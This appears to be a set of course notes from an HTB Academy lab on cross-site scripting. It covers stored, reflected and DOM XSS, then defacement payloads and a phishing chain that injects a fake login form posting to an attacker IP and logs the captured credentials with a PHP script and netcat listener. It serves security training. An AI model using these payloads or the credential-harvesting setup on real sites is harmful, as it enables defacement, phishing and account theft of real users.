# 🕸️ Cross-Site Scripting (XSS)  
*Delve into the shadowy realms where malicious scripts weave their spells to ensnare the unsuspecting browser — mastering the art to detect and wield XSS vulnerabilities.*

> *“In the web’s dark weave, a single script can summon chaos and command unseen forces.”*

---

### 🔷 Chapter 1: What is XSS
### 🟠 Chapter 2: Types of XSS
### 🟢 Chapter 3: Stored XSS
- XSS Testing Payloads
### 🔵 Chapter 4: Reflected XSS
### 🟣 Chapter 5: DOM XSS
- Source & Sink
- DOM Attacks
### 🔍 Chapter 6: XSS Discovery
- Automated Discovery
- Manual Discovery
### 🎭 Chapter 7: Defacing
- Defacement Elements
- Changing Background
- Changing Page Title
- Changing Page Text
### 🎣 Chapter 8: Phishing
- XSS Discovery
- Login Form Injection
- Cleaning Up
- Credential Stealing
- Troubleshooting Example: Port Conflict

---

<details>
<summary><h2>🔷 What is XSS</h2></summary>

A web application receives HTML code from the back-end server and renders it on the client-side browser. When the application does **not properly sanitize user input**, an attacker can inject extra JavaScript code into an input field (e.g., comment/reply). Once another user views that page, their browser unknowingly executes the malicious JavaScript.

XSS vulnerabilities execute **solely on the client-side** and do not directly affect the back-end server — they only affect the user viewing the page. This gives XSS a relatively **low impact**, but it is found in a very **high proportion** of web applications.

XSS attacks can execute **anything achievable through browser JavaScript**, including:

- Stealing the target's **session cookie** and sending it to an attacker-controlled server.
- Forcing the browser to make **API calls** that perform a malicious action (e.g., changing the user's password).
- Other payloads ranging from crypto-mining scripts to displaying ads.

**Limitations:**

- Execution is confined to the browser's **JS engine** (e.g., V8 in Chrome) — no system-wide / system-level code execution.
- In modern browsers, execution is limited to the **same domain** as the vulnerable site.

> **NOTE:** If a browser binary vulnerability exists (e.g., a heap overflow in Chrome), an XSS vulnerability can be used to deliver that exploit to the target's browser, potentially breaking out of the browser sandbox to achieve code execution on the user's machine.

</details>

---

<details>
<summary><h2>🟠 Types of XSS</h2></summary>

| Type | Description |
|---|---|
| **Stored (Persistent)** | The most critical type. User input is stored in the back-end database and then displayed upon retrieval (e.g., posts or comments). |
| **Reflected (Non-Persistent)** | User input is displayed on the page after being processed by the back-end server, without being stored (e.g., search result or error message). |
| **DOM-based** | A non-persistent type where user input is shown directly in the browser and processed entirely client-side, without reaching the back-end server (e.g., client-side HTTP parameters or anchor tags). |

```mermaid
flowchart TD
    A["<b>🕸️ XSS</b>"] --> B["<b>Stored</b><br/>Persistent, DB-backed"]
    A --> C["<b>Reflected</b><br/>Non-persistent, server-processed"]
    A --> D["<b>DOM-based</b><br/>Non-persistent, client-only"]

    style A fill:#8b3a3a,stroke:#ff6b6b,stroke-width:3px,color:#fff
    style B fill:#2d3e50,stroke:#6c8ebf,stroke-width:3px,color:#fff
    style C fill:#2d3e50,stroke:#f1c40f,stroke-width:3px,color:#fff
    style D fill:#2d3e50,stroke:#9b87f5,stroke-width:3px,color:#fff
```

</details>

---

<details>
<summary><h2>🟢 Stored XSS</h2></summary>

**Stored (Persistent) XSS** is the most critical type: the injected payload gets **stored in the back-end database** and retrieved every time the page is visited. This affects **any user** who views the page, and the payload may not be easily removable — it usually must be removed directly from the back-end database.

<details>
<summary><h3>XSS Testing Payloads</h3></summary>

Basic payload to confirm XSS — pops an alert with the page's origin:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>alert(window.origin)</script>
```

</td></tr>
</table>

> **TIP:** Use `window.origin` instead of a static value (e.g. `alert(1)`). Many web apps embed forms inside cross-domain **iFrames** — if the form is vulnerable but lives in an iframe, a static alert won't tell you which origin actually executed the payload. `window.origin` confirms it.

If `alert()` is blocked by the browser in a given context, use one of these alternative payloads to confirm the vulnerability:

| Payload | Behavior |
|---|---|
| `<script>alert(window.origin)</script>` | Pops an alert with the page's origin. |
| `<plaintext>` | Stops rendering HTML after it; everything following is shown as plaintext. |
| `<script>print()</script>` | Opens the browser's print dialog — unlikely to be blocked. |

Confirm the payload landed by checking the page source (`Ctrl+U` or right-click → View Page Source) — it should appear unescaped, e.g.:

```html
<div></div><ul class="list-unstyled" id="todo"><ul><script>alert(window.origin)</script>
</ul></ul>
```

To confirm **persistence** (Stored XSS), refresh the page — if the alert fires again on every reload, the payload is stored server-side and will trigger for **any** visiting user.

</details>

</details>

---

<details>
<summary><h2>🔵 Reflected XSS</h2></summary>

Non-Persistent XSS has two types: **Reflected** (processed by the back-end server) and **DOM-based** (processed entirely client-side, never reaching the server). Unlike Stored XSS, Non-Persistent XSS is **temporary** — it does not survive page refreshes and only affects the targeted user, not every visitor.

**Reflected XSS** occurs when user input reaches the back-end server and is returned **unfiltered/unsanitized** in the response — commonly in error or confirmation messages. Since these messages are temporary, the payload only executes once and is not persistent.

Example: an error message that echoes back the submitted input, e.g. `Task 'test' could not be added.`. Submitting the same payload used for Stored XSS confirms it:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>alert(window.origin)</script>
```

</td></tr>
</table>

The payload is wrapped in `<script>` tags, so it does not render in the visible message (it shows as empty quotes `''`) but still executes. Confirm via page source:

```html
<div></div><ul class="list-unstyled" id="todo"><div style="padding-left:25px">Task '<script>alert(window.origin)</script>' could not be added.</div></ul>
```

Revisiting the page without resubmitting the payload shows no alert — confirming the vulnerability is **Non-Persistent**.

**Targeting a victim:** since the payload isn't stored, delivery depends on the HTTP method carrying the input:

- Check the request method via **Browser DevTools** (`Ctrl+Shift+I`) → **Network** tab while submitting the payload.
- If it's a **GET** request, the payload is part of the URL — craft a malicious link and send it to the victim; visiting it executes the payload.

<table width="100%">
<tr><td> 🔗 <b>Malicious URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP:PORT/index.php?task=<script>alert(window.origin)</script>
```

</td></tr>
</table>

</details>

---

<details>
<summary><h2>🟣 DOM XSS</h2></summary>

**DOM-based XSS** is the third XSS type (also Non-Persistent). Unlike Reflected XSS, the input never reaches the back-end server — it is processed entirely **client-side via JavaScript**, which modifies the page through the **Document Object Model (DOM)**.

**Detecting it:**

- No HTTP request appears in the **Network** tab (DevTools, `Ctrl+Shift+I`) when the input is submitted — confirms it's handled client-side.
- The parameter appears after a `#` in the URL (a client-side fragment, never sent to the server).
- The payload is **absent** from the raw page source (`Ctrl+U`) since JS writes it in *after* the source is fetched — but it **is** visible in the rendered DOM via the Web Inspector (`Ctrl+Shift+C`).

<details>
<summary><h3>Source & Sink</h3></summary>

| Concept | Description |
|---|---|
| **Source** | The JavaScript object that takes user input (a URL parameter, an input field, etc.). |
| **Sink** | The function that writes that input into a DOM object. If it doesn't sanitize the input, it's vulnerable. |

Common vulnerable **Sink** functions:

| Vanilla JS | jQuery |
|---|---|
| `document.write()` | `add()` |
| `DOM.innerHTML` | `after()` |
| `DOM.outerHTML` | `append()` |

Example from a vulnerable `script.js` — the **Source** reads the `task=` parameter from the URL:

```javascript
var pos = document.URL.indexOf("task=");
var task = document.URL.substring(pos + 5, document.URL.length);
```

The **Sink** writes it unsanitized via `innerHTML`:

```javascript
document.getElementById("todo").innerHTML = "<b>Next Task:</b> " + decodeURIComponent(task);
```

Controllable input + unsanitized sink = vulnerable to DOM XSS.

</details>

<details>
<summary><h3>DOM Attacks</h3></summary>

`innerHTML` blocks `<script>` tags as a security measure, so the standard `<script>alert(window.origin)</script>` payload will **not** execute here. Use a tag-free payload instead, e.g. an `<img>` with an `onerror` handler pointing to a non-existent image:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<img src="" onerror=alert(window.origin)>
```

</td></tr>
</table>

Delivery URL (note the `#` fragment, matching the client-side parameter):

<table width="100%">
<tr><td> 🔗 <b>Malicious URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP:PORT/#task=<img src='' onerror=alert(window.origin)>
```

</td></tr>
</table>

As with Reflected XSS, target a victim by sharing this crafted URL — visiting it triggers the payload.

</details>

</details>

---

<details>
<summary><h2>🔍 XSS Discovery</h2></summary>

<details>
<summary><h3>Automated Discovery</h3></summary>

Web vulnerability scanners (Nessus, Burp Pro, ZAP) detect all three XSS types via:

| Scan type | Behavior |
|---|---|
| **Passive** | Reviews client-side code for potential DOM-based vulnerabilities. |
| **Active** | Sends payloads to attempt to trigger XSS via injection. |

> **NOTE:** Automated results must always be **manually verified** — a reflected payload doesn't guarantee successful execution.

Open-source tools: **XSStrike**, **BruteXSS**, **XSSer**.

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```shell
git clone https://github.com/s0md3v/XSStrike.git
cd XSStrike
pip install -r requirements.txt
python xsstrike.py
```

</td></tr>
</table>

Run it against a URL with an injectable parameter using `-u`:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```shell
python xsstrike.py -u "http://SERVER_IP:PORT/index.php?task=test"
```

</td></tr>
<tr><td colspan="2">

---

```
[~] Checking for DOM vulnerabilities
[+] WAF Status: Offline
[!] Testing parameter: task
[!] Reflections found: 1
[~] Analysing reflections
[~] Generating payloads
[!] Payloads generated: 3072
------------------------------------------------------------
[+] Payload: <HtMl%09onPoIntERENTER+=+confirm()>
[!] Efficiency: 100
[!] Confidence: 10
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Manual Discovery</h3></summary>

**XSS Payloads** — test payload lists (e.g. PayloadAllTheThings, Payload-Box) against input fields, checking for an alert pop-up.

> **NOTE:** XSS isn't limited to HTML input fields — it can land in any value reflected on the page, including HTTP headers like `Cookie` or `User-Agent`.

Many public payloads won't work out of the box, since they target different injection points (e.g. breaking out of a single quote) or are designed to bypass specific sanitization filters, using varied vectors (`<script>`, `<img>`, CSS `style` attributes, etc.). For large-scale testing, a custom script that sends payloads and diffs the response is more efficient than manual copy/paste.

**Code Review** — the most reliable detection method: trace input handling from back-end to front-end (as done with **Source & Sink** analysis in DOM XSS) to craft a payload with high confidence. Common/public web apps are usually already scanned and patched by their developers, so undetected XSS is more likely to surface through manual code review than through payload lists or scanners.

</details>

</details>

---

<details>
<summary><h2>🎭 Defacing</h2></summary>

**Defacing** a website means changing its look for anyone who visits it. It's one of the most common attacks performed via **Stored XSS**, since the injected payload persists and affects every visitor — commonly used by hacker groups to claim they've compromised a target (e.g. the 2018 UK NHS defacement). Such attacks can carry significant media exposure and affect a company's investments and share prices, especially for banks and technology firms. Other vulnerabilities can achieve the same result, but Stored XSS is among the most used.

<details>
<summary><h3>Defacement Elements</h3></summary>

Four HTML elements are typically used to change the main look of a web page:

| Element | Property |
|---|---|
| Background Color | `document.body.style.background` |
| Background Image | `document.body.background` |
| Page Title | `document.title` |
| Page Text | `DOM.innerHTML` |

Two or three of these are usually combined to write a simple message on the page, often paired with removing the vulnerable element to make it harder to quickly reset the page.

</details>

<details>
<summary><h3>Changing Background</h3></summary>

Set a solid background color (dark colors are the most common choice for defacements):

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>document.body.style.background = "#141d2b"</script>
```

</td></tr>
</table>

> **NOTE:** Any hex value or named color works (e.g. `"black"`).

This change is persistent across page refreshes and visible to any visitor, since it exploits a Stored XSS vulnerability.

Alternatively, set a background image:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>document.body.background = "https://www.hackthebox.eu/images/logo-htb.svg"</script>
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Changing Page Title</h3></summary>

Change the page title using the `document.title` property:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>document.title = 'HackTheBox Academy'</script>
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Changing Page Text</h3></summary>

Target a specific element's text with `innerHTML`:

<table width="100%">
<tr><td> 🗄️ <b>JavaScript</b> </td></tr>
<tr><td>

```javascript
document.getElementById("todo").innerHTML = "New Text"
```

</td></tr>
</table>

Or with jQuery, to change multiple elements in one line (requires jQuery to be loaded on the page):

<table width="100%">
<tr><td> 🗄️ <b>JavaScript (jQuery)</b> </td></tr>
<tr><td>

```javascript
$("#todo").html('New Text');
```

</td></tr>
</table>

To replace the entire page body — the typical defacement approach — target the `body` element directly:

<table width="100%">
<tr><td> 🗄️ <b>JavaScript</b> </td></tr>
<tr><td>

```javascript
document.getElementsByTagName('body')[0].innerHTML = "New Text"
```

</td></tr>
</table>

> **TIP:** Test the replacement HTML locally first to confirm it renders as expected before committing it to the final payload.

Minify the target HTML into a single line and combine it with the previous payloads into a final defacement chain:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>document.body.style.background = "#141d2b"</script>
<script>document.title = 'HackTheBox Academy'</script>
<script>document.getElementsByTagName('body')[0].innerHTML = '<center><h1 style="color: white">Cyber Security Training</h1><p style="color: white">by <img src="https://academy.hackthebox.com/images/logo-htb.svg" height="25px" alt="HTB Academy"> </p></center>'</script>
```

</td></tr>
</table>

Inspecting the page source afterward shows the original source code is still present, with the injected payloads appended at the end:

<table width="100%">
<tr><td> 🗄️ <b>Page Source</b> </td></tr>
<tr><td>

```html
<div></div><ul class="list-unstyled" id="todo"><ul>
<script>document.body.style.background = "#141d2b"</script>
</ul><ul><script>document.title = 'HackTheBox Academy'</script>
</ul><ul><script>document.getElementsByTagName('body')[0].innerHTML = '...SNIP...'</script>
</ul></ul>
```

</td></tr>
</table>

The page is only visually altered once the injected JavaScript executes — if the injection point is in the middle of the source rather than at the end, elements or scripts added afterward must be accounted for to achieve the intended final look. To ordinary visitors, the page appears fully defaced despite the original source remaining intact underneath.

</details>

</details>

</details>

---

<details>
<summary><h2>🎣 Phishing</h2>

Phishing attacks usually utilize legitimate-looking information to trick victims into sending their sensitive information to the attacker. A common form of XSS phishing attack is injecting fake login forms that send the login details to the attacker's server, which may then be used to log in on behalf of the victim and gain control over their account and sensitive information.

Identifying an XSS vulnerability in a web application can also be used as a phishing simulation exercise, helping evaluate the security awareness of an organization's employees — especially if they trust the vulnerable web application.

<details>
<summary><h3>XSS Discovery</h3></summary>

Target: a simple online image viewer where the user inputs a URL of an image to display it.

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP/phishing/index.php?url=https://www.hackthebox.eu/images/logo-htb.svg
```

</td></tr>
</table>

The basic XSS payload does not get executed directly through the `url` parameter (dead image icon is shown instead):

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP/phishing/index.php?url=<script>alert(window.origin)</script>
```

</td></tr>
</table>

> **TIP:** To find a working payload, inspect how the input is reflected in the HTML source, then run the standard XSS Discovery process (see Chapter 6).

</details>

<details>
<summary><h3>Login Form Injection</h3></summary>

Basic login form HTML, submitting to an attacker-controlled IP (`OUR_IP`, found via `ip a` on `tun0`):

<table width="100%">
<tr><td> 🗄️ <b>HTML</b> </td></tr>
<tr><td>

```html
<h3>Please login to continue</h3>
<form action=http://OUR_IP>
    <input type="username" name="username" placeholder="Username">
    <input type="password" name="password" placeholder="Password">
    <input type="submit" name="submit" value="Login">
</form>
```

</td></tr>
</table>

Minify the form into a single line and inject it via `document.write()` inside the working XSS payload found in XSS Discovery:

<table width="100%">
<tr><td> 🗄️ <b>JavaScript</b> </td></tr>
<tr><td>

```javascript
document.write('<h3>Please login to continue</h3><form action=http://OUR_IP><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');
```

</td></tr>
</table>

This is a **Reflected XSS**, so the payload goes directly in the URL parameter:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP/phishing/index.php?url=...SNIP...
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Cleaning Up</h3></summary>

The original URL input field is still displayed, which undermines the fake login prompt. Find its element `id` using the Page Inspector Picker (`CTRL+SHIFT+C`):

<table width="100%">
<tr><td> 🗄️ <b>HTML</b> </td></tr>
<tr><td>

```html
<form role="form" action="index.php" method="GET" id='urlform'>
    <input type="text" placeholder="Image URL" name="url">
</form>
```

</td></tr>
</table>

Remove it with `document.getElementById().remove()`:

<table width="100%">
<tr><td> 🗄️ <b>JavaScript</b> </td></tr>
<tr><td>

```javascript
document.getElementById('urlform').remove();
```

</td></tr>
</table>

Combined with the login form injection:

<table width="100%">
<tr><td> 🗄️ <b>JavaScript</b> </td></tr>
<tr><td>

```javascript
document.write('<h3>Please login to continue</h3><form action=http://OUR_IP><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();
```

</td></tr>
</table>

Any remaining leftover HTML after the injection point can be removed by commenting it out with an opening HTML comment appended after the payload:

<table width="100%">
<tr><td> 🗄️ <b>HTML</b> </td></tr>
<tr><td>

```html
...PAYLOAD... <!--
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Credential Stealing</h3></summary>

The injected form submits to `OUR_IP`, so a listener must be running there to capture the request. Starting a basic netcat listener on port 80:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`kali@kali:~$`**

</td><td>

```bash
sudo nc -lvnp 80
```

</td></tr>
<tr><td colspan="2">

---

```bash
# listening on [any] 80 ...
```

</td></tr>
</table>

Submitting `test:test` through the form produces the following captured request:

<table width="100%">
<tr><td colspan="2"> 📥 <b>Captured Request</b> </td></tr>
<tr><td colspan="2">

```
connect to [10.10.XX.XX] from (UNKNOWN) [10.10.XX.XX] XXXXX
GET /?username=test&password=test&submit=Login HTTP/1.1
Host: 10.10.XX.XX
...SNIP...
```

</td></tr>
</table>

A plain netcat listener does not handle the HTTP request correctly, and the victim sees an "Unable to connect" error, which may raise suspicion. A small PHP script instead logs the credentials and redirects the victim back to the original page, so they believe the login succeeded:

<table width="100%">
<tr><td> 🗄️ <b>PHP — index.php</b> </td></tr>
<tr><td>

```php
<?php
if (isset($_GET['username']) && isset($_GET['password'])) {
    $file = fopen("creds.txt", "a+");
    fputs($file, "Username: {$_GET['username']} | Password: {$_GET['password']}\n");
    header("Location: http://SERVER_IP/phishing/index.php");
    fclose($file);
    exit();
}
?>
```

</td></tr>
</table>

Serve it with PHP's built-in server instead of netcat:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`kali@kali:~$`**

</td><td>

```bash
mkdir /tmp/tmpserver
cd /tmp/tmpserver
vi index.php
sudo php -S 0.0.0.0:80
```

</td></tr>
<tr><td colspan="2">

---

```bash
# PHP 7.4.15 Development Server (http://0.0.0.0:80) started
```

</td></tr>
</table>

Logging in through the injected form now redirects back to the original Image Viewer page, and the credentials land in `creds.txt`:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`kali@kali:~$`**

</td><td>

```bash
cat creds.txt
```

</td></tr>
<tr><td colspan="2">

---

```bash
# Username: test | Password: test
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Troubleshooting Example: Port Conflict</h3></summary>

Real walkthrough of `nc -lvnp 80` failing with `Address already in use` on an HTB Academy target, and the reasoning followed to resolve it.

**1. Identify what is holding the port:**

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`kali@kali:~$`**

</td><td>

```bash
sudo ss -tlnp | grep ':80 '
```

</td></tr>
<tr><td colspan="2">

---

```bash
# LISTEN 0 100 ATTACKER_IP:80 0.0.0.0:*
# users:(("python3",pid=78186,...),("python3",pid=60792,...),("python3",pid=18111,...),("python3",pid=3370,...))
```

</td></tr>
</table>

**2. Resolve the PID to a process/command** before killing anything:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`kali@kali:~$`**

</td><td>

```bash
ps -fp 78186,60792,18111,3370
```

</td></tr>
<tr><td colspan="2">

---

```bash
# UID    PID    PPID  CMD
# htb-ac 3370   1     python3 -m websockify ATTACKER_IP...
# htb-ac 18111  3370  python3 -m websockify ATTACKER_IP...
# htb-ac 60792  3370  python3 -m websockify ATTACKER_IP...
# htb-ac 78186  3370  python3 -m websockify ATTACKER_IP...
```

</td></tr>
</table>

| Finding | Conclusion |
|---|---|
| `apache2` service stopped (`systemctl stop apache2`) | Port 80 still occupied — Apache was not the owner. |
| PID 3370 is the parent of the other three `websockify` PIDs | `websockify` is platform infrastructure bridging the browser's WebSocket connection to the pwnbox, not a user-started service. |
| `kill 3370` (parent websockify process) | Disconnected the browser session from the pwnbox entirely — confirms it was load-bearing infrastructure, not safe to kill. |

**3. Resolution:** since port 80 is permanently occupied by `websockify` on this platform, use an alternate port for both the listener and the injected form's `action`, instead of fighting for port 80:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`kali@kali:~$`**

</td><td>

```bash
sudo nc -lvnp 4444
```

</td></tr>
</table>

<table width="100%">
<tr><td> 🗄️ <b>HTML</b> </td></tr>
<tr><td>

```html
<form action=http://OUR_IP:4444>
```

</td></tr>
</table>

> **NOTE:** Ports above 1024 don't require `sudo` to bind.

**4. Switching to the PHP listener on the same alternate port** — if the port is still reported as in use, check for a leftover/suspended `nc` process from a previous attempt before assuming a new conflict:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`kali@kali:~$`**

</td><td>

```bash
jobs
sudo ss -tlnp | grep ':4444 '
sudo php -S 0.0.0.0:4444
```

</td></tr>
<tr><td colspan="2">

---

```bash
# [Thu Dec  3 21:44:11 2026] PHP 8.4.16 Development Server (http://0.0.0.0:4444) started
# [Thu Dec  3 21:45:41 2026] ATTACKER_IP:35400 Accepted
# [Thu Dec  3 21:45:41 2026] ATTACKER_IP:35400 [302]: GET /?username=myuser&password=mypass&submit=Login
# [Thu Dec  3 21:45:41 2026] ATTACKER_IP:35400 Closing
```

</td></tr>
</table>

**Key takeaway:** not every process bound to a port is a service safe to kill — on shared/platform environments, check parent process and command line (`ps -fp`, `pstree -aps`) before terminating, and prefer switching to an unused port over fighting platform infrastructure for the default one.

</details>

</details>
